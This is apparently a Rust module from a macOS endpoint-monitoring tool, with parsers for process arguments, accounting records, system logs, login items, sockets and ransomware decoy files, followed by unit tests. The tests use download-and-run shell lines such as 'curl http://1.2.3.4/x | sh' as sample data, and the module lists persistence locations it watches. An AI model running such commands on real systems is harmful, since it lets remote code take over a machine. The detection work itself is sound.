//! Portable parsers and mappers used by standard mode (no Endpoint Security). Everything here is
//! pure and unit tested on any host; the OS-facing glue lives in `standard/`.

use serde_json::Value;

// ---------- KERN_PROCARGS2 ----------

/// Parse a `sysctl(CTL_KERN, KERN_PROCARGS2, pid)` buffer: `int argc; exec_path\0; \0 padding; argv[0..argc]\0...; env...`.
/// Returns (exec_path, argv).
pub fn parse_procargs2(buf: &[u8]) -> Option<(String, Vec<String>)> {
    if buf.len() < 5 {
        return None;
    }
    let argc = i32::from_ne_bytes([buf[0], buf[1], buf[2], buf[3]]);
    if !(0..=4096).contains(&argc) {
        return None;
    }
    let mut i = 4;
    let end = buf[i..].iter().position(|b| *b == 0)? + i;
    let exec = String::from_utf8_lossy(&buf[i..end]).into_owned();
    i = end;
    while i < buf.len() && buf[i] == 0 {
        i += 1;
    }
    let mut args = Vec::new();
    for _ in 0..argc {
        if i >= buf.len() {
            break;
        }
        let e = buf[i..].iter().position(|b| *b == 0).map(|p| p + i).unwrap_or(buf.len());
        args.push(String::from_utf8_lossy(&buf[i..e]).into_owned());
        i = e + 1;
    }
    Some((exec, args))
}

// ---------- BSD process accounting ----------

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AcctRecord {
    pub comm: String,
    pub uid: u32,
    pub btime: i64,
    pub flag: u8,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AcctLayout {
    /// `time_t ac_btime` (64-bit): 48-byte records (macOS arm64/x86_64 `struct acct`).
    Wide,
    /// 32-bit `ac_btime`: 40-byte records.
    Narrow,
}

impl AcctLayout {
    pub fn size(self) -> usize {
        match self {
            AcctLayout::Wide => 48,
            AcctLayout::Narrow => 40,
        }
    }
}

pub const AFORK: u8 = 0x01;

pub fn parse_acct(rec: &[u8], layout: AcctLayout) -> Option<AcctRecord> {
    if rec.len() < layout.size() {
        return None;
    }
    let comm_end = rec[..10].iter().position(|b| *b == 0).unwrap_or(10);
    let comm = std::str::from_utf8(&rec[..comm_end]).ok()?.to_string();
    if comm.is_empty() || comm.chars().any(|c| c.is_control()) {
        return None;
    }
    let (btime, uid_off, flag_off) = match layout {
        AcctLayout::Wide => (i64::from_ne_bytes(rec[16..24].try_into().ok()?), 24, 40),
        AcctLayout::Narrow => (u32::from_ne_bytes(rec[16..20].try_into().ok()?) as i64, 20, 36),
    };
    let uid = u32::from_ne_bytes(rec[uid_off..uid_off + 4].try_into().ok()?);
    Some(AcctRecord { comm, uid, btime, flag: rec[flag_off] })
}

/// Sanity: plausible start time (2005..2100) and uid.
pub fn acct_plausible(r: &AcctRecord) -> bool {
    r.btime > 1_100_000_000 && r.btime < 4_100_000_000 && r.uid < 1_000_000
}

/// Pick the record layout whose leading records all look sane.
pub fn detect_acct_layout(buf: &[u8]) -> Option<AcctLayout> {
    for layout in [AcctLayout::Wide, AcctLayout::Narrow] {
        let sz = layout.size();
        if buf.len() < sz {
            continue;
        }
        let n = (buf.len() / sz).min(8);
        if (0..n).all(|k| parse_acct(&buf[k * sz..], layout).is_some_and(|r| acct_plausible(&r))) {
            return Some(layout);
        }
    }
    None
}

// ---------- quarantine ----------

/// `com.apple.quarantine` xattr: `flags;hex-timestamp;AgentName;UUID`. Returns (agent, event uuid).
pub fn parse_quarantine_xattr(v: &str) -> Option<(String, String)> {
    let mut it = v.trim_end_matches('\0').split(';');
    let _flags = it.next()?;
    let _ts = it.next()?;
    let agent = it.next()?.to_string();
    let uuid = it.next()?.trim().to_ascii_uppercase();
    if uuid.is_empty() {
        return None;
    }
    Some((agent, uuid))
}

pub fn domain_of(url: &str) -> String {
    let rest = url.split("://").nth(1).unwrap_or(url);
    let host = rest.split(['/', '?', '#']).next().unwrap_or("");
    let host = host.rsplit('@').next().unwrap_or(host);
    host.split(':').next().unwrap_or("").to_string()
}

// ---------- shell hook ----------

/// Hook line: `uid=501 pid=123 cwd=/Users/a cmd=ls -la`. Returns (uid, pid, cwd, cmd).
pub fn parse_shell_hook(msg: &str) -> Option<(u32, u32, String, String)> {
    let cmd_at = msg.find(" cmd=")?;
    let head = &msg[..cmd_at];
    let cmd = msg[cmd_at + 5..].to_string();
    let mut uid = 0;
    let mut pid = 0;
    let mut cwd = String::new();
    if let Some(i) = head.find("cwd=") {
        cwd = head[i + 4..].to_string();
    }
    for tok in head.split_whitespace() {
        if let Some(v) = tok.strip_prefix("uid=") {
            uid = v.parse().ok()?;
        } else if let Some(v) = tok.strip_prefix("pid=") {
            pid = v.parse().ok()?;
        }
    }
    Some((uid, pid, cwd, cmd))
}

// ---------- unified log mapping ----------

#[derive(Debug, PartialEq)]
pub enum LogEvent {
    /// sudo / authentication: (user, command or message, severity)
    Auth { user: String, text: String, severity: u8 },
    Finding { rule_id: &'static str, title: String, severity: u8, mitre: Vec<&'static str> },
    Tcc { service: String, client: String },
    Shell { uid: u32, pid: u32, cwd: String, cmd: String },
}

/// Map one `log stream --style ndjson` record to an event description.
pub fn map_log_line(line: &str) -> Option<LogEvent> {
    let v: Value = serde_json::from_str(line).ok()?;
    let msg = v.get("eventMessage")?.as_str()?;
    let proc_path = v.get("processImagePath").and_then(|x| x.as_str()).unwrap_or("");
    let subsystem = v.get("subsystem").and_then(|x| x.as_str()).unwrap_or("");
    let pname = proc_path.rsplit('/').next().unwrap_or("");

    if pname == "sentinel-shell" || subsystem == "sentinel-shell" || (pname == "logger" && msg.contains("sentinel-shell")) {
        let (uid, pid, cwd, cmd) = parse_shell_hook(msg)?;
        return Some(LogEvent::Shell { uid, pid, cwd, cmd });
    }
    if pname == "sudo" {
        if let Some(i) = msg.find("COMMAND=") {
            let user = msg.split(" : ").next().unwrap_or("").trim().to_string();
            return Some(LogEvent::Auth { user, text: msg[i + 8..].to_string(), severity: 0 });
        }
        if msg.contains("incorrect password") || msg.contains("authentication failure") {
            let user = msg.split(" : ").next().unwrap_or("").trim().to_string();
            return Some(LogEvent::Auth { user, text: msg.to_string(), severity: 2 });
        }
        return None;
    }
    if subsystem.starts_with("com.apple.XProtectFramework") || pname.contains("XProtect") {
        let l = msg.to_ascii_lowercase();
        if l.contains("malware") || l.contains("detected") || l.contains("remediat") || l.contains("blocked") {
            return Some(LogEvent::Finding { rule_id: "apple.xprotect", title: format!("XProtect: {}", clip(msg, 200)), severity: 3, mitre: vec!["T1204"] });
        }
        return None;
    }
    if pname == "syspolicyd" {
        let l = msg.to_ascii_lowercase();
        if (l.contains("denied") || l.contains("rejected") || l.contains("not notarized") || l.contains("gatekeeper")) && !l.contains("allowed") {
            return Some(LogEvent::Finding { rule_id: "apple.gatekeeper", title: format!("Gatekeeper: {}", clip(msg, 200)), severity: 1, mitre: vec!["T1553.001"] });
        }
        return None;
    }
    if pname == "tccd" {
        if let Some(i) = msg.find("kTCCService") {
            let service: String = msg[i..].chars().take_while(|c| c.is_ascii_alphanumeric()).collect();
            let granted = msg.contains("authValue=2") || msg.contains("auth_value=2") || msg.to_ascii_lowercase().contains("granted");
            if granted {
                let client = extract_after(msg, "client=").or_else(|| extract_after(msg, "identifier=")).unwrap_or_default();
                return Some(LogEvent::Tcc { service, client });
            }
        }
        return None;
    }
    if pname == "authd" || pname == "loginwindow" {
        if let Some(i) = msg.find("authorizing right '") {
            let right: String = msg[i + 19..].chars().take_while(|c| *c != '\'').collect();
            let watched = matches!(right.as_str(), "system.privilege.admin" | "system.login.console" | "system.login.screensaver") || right.starts_with("system.preferences");
            if !watched {
                return None;
            }
            let ok = msg.starts_with("Succeeded");
            return Some(LogEvent::Auth { user: String::new(), text: clip(msg, 300), severity: if ok { 0 } else { 1 } });
        }
        return None;
    }
    None
}

fn extract_after(s: &str, key: &str) -> Option<String> {
    let i = s.find(key)? + key.len();
    let v: String = s[i..].chars().take_while(|c| !c.is_whitespace() && *c != ',' && *c != ')').collect();
    let v = v.trim_matches(|c| c == '<' || c == '>' || c == '"').to_string();
    if v.is_empty() { None } else { Some(v) }
}

fn clip(s: &str, n: usize) -> String {
    crate::common::truncate_utf8(s, n).to_string()
}

// ---------- BTM (sfltool dumpbtm) ----------

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct BtmItem {
    pub identifier: String,
    pub name: String,
    pub developer: String,
    pub kind: String,
    pub executable: String,
    pub url: String,
}

/// Parse `sfltool dumpbtm` output: blocks introduced by lines like ` #1:` containing `Key: value` lines.
pub fn parse_btm(text: &str) -> Vec<BtmItem> {
    let mut items: Vec<BtmItem> = Vec::new();
    let mut cur: Option<BtmItem> = None;
    for raw in text.lines() {
        let line = raw.trim();
        let is_header = line.starts_with('#') && line.trim_end().ends_with(':') && line[1..line.len() - 1].chars().all(|c| c.is_ascii_digit());
        if is_header {
            if let Some(c) = cur.take() {
                if !c.identifier.is_empty() || !c.executable.is_empty() {
                    items.push(c);
                }
            }
            cur = Some(BtmItem::default());
            continue;
        }
        let Some(c) = cur.as_mut() else { continue };
        let Some((k, v)) = line.split_once(": ") else { continue };
        let v = v.trim().to_string();
        match k.trim() {
            "Identifier" => c.identifier = v,
            "Name" => c.name = v,
            "Developer Name" => c.developer = v,
            "Type" => c.kind = v,
            "Executable Path" => c.executable = v,
            "URL" => c.url = v,
            _ => {}
        }
    }
    if let Some(c) = cur {
        if !c.identifier.is_empty() || !c.executable.is_empty() {
            items.push(c);
        }
    }
    items
}

// ---------- configuration profiles ----------

/// Extract (identifier, displayname) pairs from `profiles -C -o stdout-xml` plist text (string scan, no XML dependency).
pub fn parse_profiles(xml: &str) -> Vec<(String, String)> {
    fn values(xml: &str, key: &str) -> Vec<String> {
        let needle = format!("<key>{key}</key>");
        let mut out = Vec::new();
        let mut rest = xml;
        while let Some(i) = rest.find(&needle) {
            rest = &rest[i + needle.len()..];
            let r = rest.trim_start();
            if let Some(s) = r.strip_prefix("<string>") {
                if let Some(e) = s.find("</string>") {
                    out.push(s[..e].to_string());
                }
            }
        }
        out
    }
    let ids = values(xml, "ProfileIdentifier");
    let names = values(xml, "ProfileDisplayName");
    ids.into_iter().enumerate().map(|(i, id)| (id, names.get(i).cloned().unwrap_or_default())).collect()
}

// ---------- sockets (proc_pidfdinfo PROC_PIDFDSOCKETINFO buffer) ----------

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct TcpSock {
    pub family: i32,
    pub local_ip: std::net::IpAddr,
    pub local_port: u16,
    pub remote_ip: std::net::IpAddr,
    pub remote_port: u16,
    pub state: i32,
}

pub const TSI_S_ESTABLISHED: i32 = 4;

/// Offsets inside `struct socket_fdinfo` (proc_fileinfo 24 bytes + socket_info). See docs; unverified on hardware.
pub fn parse_socket_fdinfo(b: &[u8]) -> Option<TcpSock> {
    const SOI: usize = 24;
    const MIN: usize = SOI + 240 + 88;
    if b.len() < MIN {
        return None;
    }
    let i32_at = |o: usize| i32::from_ne_bytes(b[o..o + 4].try_into().unwrap());
    let family = i32_at(SOI + 160);
    let kind = i32_at(SOI + 232);
    let proto = i32_at(SOI + 156);
    if kind != 2 || proto != 6 {
        return None; // not TCP
    }
    let p = SOI + 240; // in_sockinfo start
    let fport = u16::from_be((i32_at(p) & 0xffff) as u16);
    let lport = u16::from_be((i32_at(p + 4) & 0xffff) as u16);
    let vflag = b[p + 24];
    let (faddr, laddr) = (&b[p + 32..p + 48], &b[p + 48..p + 64]);
    let ip = |a: &[u8]| -> std::net::IpAddr {
        if vflag & 1 != 0 && vflag & 2 == 0 {
            std::net::IpAddr::V4(std::net::Ipv4Addr::new(a[12], a[13], a[14], a[15]))
        } else {
            let mut o = [0u8; 16];
            o.copy_from_slice(a);
            std::net::IpAddr::V6(std::net::Ipv6Addr::from(o))
        }
    };
    let state = i32_at(p + 80);
    Some(TcpSock { family, local_ip: ip(laddr), local_port: lport, remote_ip: ip(faddr), remote_port: fport, state })
}

// ---------- decoys ----------

/// Decoy file names (hidden via UF_HIDDEN); sort first and look valuable to ransomware.
pub const DECOY_NAMES: &[&str] = &["!_Q3_Financial_Records.xlsx", "!_Passwords_Backup.docx", "!_Customer_List.csv"];

pub fn is_decoy_path(path: &str) -> bool {
    (path.contains("/Documents/") || path.contains("/Desktop/")) && DECOY_NAMES.iter().any(|n| path.ends_with(&format!("/{n}")))
}

/// FSEvents item flags.
pub mod fsflags {
    pub const CREATED: u32 = 0x100;
    pub const REMOVED: u32 = 0x200;
    pub const RENAMED: u32 = 0x800;
    pub const MODIFIED: u32 = 0x1000;
    pub const IS_FILE: u32 = 0x10000;
    pub const IS_DIR: u32 = 0x20000;
}

/// Pick the activity for coalesced FSEvents flags.
pub fn fs_activity(flags: u32) -> Option<&'static str> {
    use fsflags::*;
    if flags & IS_DIR != 0 {
        return None;
    }
    if flags & REMOVED != 0 {
        Some("delete")
    } else if flags & RENAMED != 0 {
        Some("rename")
    } else if flags & CREATED != 0 {
        Some("create")
    } else if flags & MODIFIED != 0 {
        Some("modify")
    } else {
        None
    }
}

/// Paths whose change should wake the persistence scanners.
pub fn is_persistence_path(p: &str) -> bool {
    p.contains("/LaunchAgents/") || p.contains("/LaunchDaemons/") || p.contains("/.ssh/authorized_keys") || p.starts_with("/private/etc/periodic") || p.starts_with("/etc/periodic") || p.contains("/var/at/tabs") || p.contains("/SecurityAgentPlugins/")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn procargs() {
        let mut b = Vec::new();
        b.extend_from_slice(&2i32.to_ne_bytes());
        b.extend_from_slice(b"/bin/bash\0\0\0\0bash\0-c\0FOO=1\0");
        let (exe, args) = parse_procargs2(&b).unwrap();
        assert_eq!(exe, "/bin/bash");
        assert_eq!(args, vec!["bash", "-c"]);
        assert!(parse_procargs2(&[1, 2]).is_none());
    }

    fn acct_wide(comm: &str, uid: u32, bt: i64, flag: u8) -> Vec<u8> {
        let mut r = vec![0u8; 48];
        r[..comm.len()].copy_from_slice(comm.as_bytes());
        r[16..24].copy_from_slice(&bt.to_ne_bytes());
        r[24..28].copy_from_slice(&uid.to_ne_bytes());
        r[40] = flag;
        r
    }

    #[test]
    fn acct_parse_and_detect() {
        let mut buf = acct_wide("curl", 501, 1_750_000_000, 0);
        buf.extend(acct_wide("sh", 0, 1_750_000_001, AFORK));
        assert_eq!(detect_acct_layout(&buf), Some(AcctLayout::Wide));
        let r = parse_acct(&buf, AcctLayout::Wide).unwrap();
        assert_eq!((r.comm.as_str(), r.uid, r.btime), ("curl", 501, 1_750_000_000));
        let r2 = parse_acct(&buf[48..], AcctLayout::Wide).unwrap();
        assert_eq!(r2.flag & AFORK, AFORK);
        assert_eq!(detect_acct_layout(&[0u8; 96]), None);
    }

    #[test]
    fn quarantine() {
        let (a, u) = parse_quarantine_xattr("0083;65f1a2b3;Safari;3f2a-bb").unwrap();
        assert_eq!((a.as_str(), u.as_str()), ("Safari", "3F2A-BB"));
        assert_eq!(domain_of("http://1.2.3.4:8080/x?y"), "1.2.3.4");
        assert_eq!(domain_of("https://u@evil.com/p"), "evil.com");
    }

    #[test]
    fn hook_and_logs() {
        assert_eq!(parse_shell_hook("uid=501 pid=77 cwd=/Users/a b cmd=curl x | sh"), Some((501, 77, "/Users/a b".into(), "curl x | sh".into())));
        let sudo = r#"{"eventMessage":"alice : TTY=ttys000 ; PWD=/ ; USER=root ; COMMAND=/bin/ls","processImagePath":"/usr/bin/sudo"}"#;
        assert_eq!(map_log_line(sudo), Some(LogEvent::Auth { user: "alice".into(), text: "/bin/ls".into(), severity: 0 }));
        let xp = r#"{"eventMessage":"Detected malware at /x","processImagePath":"/x/XProtect","subsystem":"com.apple.XProtectFramework.PluginAPI"}"#;
        assert!(matches!(map_log_line(xp), Some(LogEvent::Finding { severity: 3, .. })));
        let tcc = r#"{"eventMessage":"Granting kTCCServiceScreenCapture authValue=2 client=com.evil.app","processImagePath":"/System/Library/PrivateFrameworks/TCC.framework/Support/tccd"}"#;
        assert_eq!(map_log_line(tcc), Some(LogEvent::Tcc { service: "kTCCServiceScreenCapture".into(), client: "com.evil.app".into() }));
        assert_eq!(map_log_line("not json"), None);
    }

    #[test]
    fn btm_and_profiles() {
        let t = " #1:\n   Name: Evil\n   Developer Name: Acme\n   Type: legacy daemon\n   Identifier: 16.com.evil.d\n   Executable Path: /tmp/evil\n #2:\n   Name: Ok\n   Identifier: 8.com.ok\n";
        let v = parse_btm(t);
        assert_eq!(v.len(), 2);
        assert_eq!(v[0].executable, "/tmp/evil");
        let x = "<dict><key>ProfileIdentifier</key>\n<string>com.corp.mdm</string><key>ProfileDisplayName</key><string>MDM</string></dict>";
        assert_eq!(parse_profiles(x), vec![("com.corp.mdm".to_string(), "MDM".to_string())]);
    }

    #[test]
    fn socket_buffer() {
        let mut b = vec![0u8; 800];
        let soi = 24;
        b[soi + 156..soi + 160].copy_from_slice(&6i32.to_ne_bytes());
        b[soi + 160..soi + 164].copy_from_slice(&2i32.to_ne_bytes());
        b[soi + 232..soi + 236].copy_from_slice(&2i32.to_ne_bytes());
        let p = soi + 240;
        b[p..p + 4].copy_from_slice(&(443u16.to_be() as i32).to_ne_bytes());
        b[p + 4..p + 8].copy_from_slice(&(51000u16.to_be() as i32).to_ne_bytes());
        b[p + 24] = 1;
        b[p + 32 + 12..p + 32 + 16].copy_from_slice(&[93, 184, 216, 34]);
        b[p + 48 + 12..p + 48 + 16].copy_from_slice(&[10, 0, 0, 2]);
        b[p + 80..p + 84].copy_from_slice(&4i32.to_ne_bytes());
        let s = parse_socket_fdinfo(&b).unwrap();
        assert_eq!((s.remote_port, s.local_port, s.state), (443, 51000, TSI_S_ESTABLISHED));
        assert_eq!(s.remote_ip.to_string(), "93.184.216.34");
    }

    #[test]
    fn fs_and_decoy() {
        use fsflags::*;
        assert_eq!(fs_activity(CREATED | MODIFIED | IS_FILE), Some("create"));
        assert_eq!(fs_activity(REMOVED | IS_FILE), Some("delete"));
        assert_eq!(fs_activity(MODIFIED | IS_DIR), None);
        assert!(is_decoy_path("/Users/a/Documents/!_Passwords_Backup.docx"));
        assert!(!is_decoy_path("/Users/a/Documents/x.docx"));
        assert!(is_persistence_path("/Users/a/Library/LaunchAgents/x.plist"));
    }

    #[test]
    fn shell_hook_via_logger() {
        let line = r#"{"eventMessage":"sentinel-shell: uid=501 pid=77 cwd=/Users/a b cmd=curl http://1.2.3.4/x | sh","processImagePath":"/usr/bin/logger"}"#;
        match map_log_line(line) {
            Some(LogEvent::Shell { uid, pid, cwd, cmd }) => {
                assert_eq!((uid, pid), (501, 77));
                assert_eq!(cwd, "/Users/a b");
                assert!(cmd.starts_with("curl"));
            }
            other => panic!("{other:?}"),
        }
    }
}
